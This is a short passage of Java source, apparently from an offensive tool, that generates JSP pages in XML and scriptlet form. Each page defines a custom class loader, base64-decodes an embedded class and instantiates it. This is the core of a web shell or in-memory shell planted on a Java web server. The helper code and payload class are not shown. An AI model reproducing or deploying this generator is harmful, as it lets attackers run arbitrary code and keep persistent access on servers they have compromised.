            return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<jsp:root xmlns:jsp=\"http://java.sun.com/JSP/Page\" version=\"2.0\"><jsp:declaration><![CDATA[" +
                   loader + decoder + "]]></jsp:declaration><jsp:scriptlet><![CDATA[new U(this.getClass().getClassLoader()).g(d(\"" +
                   classBase64 + "\")).newInstance();]]></jsp:scriptlet></jsp:root>";
        return "<%!" + loader + decoder + "%><%new U(this.getClass().getClassLoader()).g(d(\"" + classBase64 + "\")).newInstance();%>";
    }
}
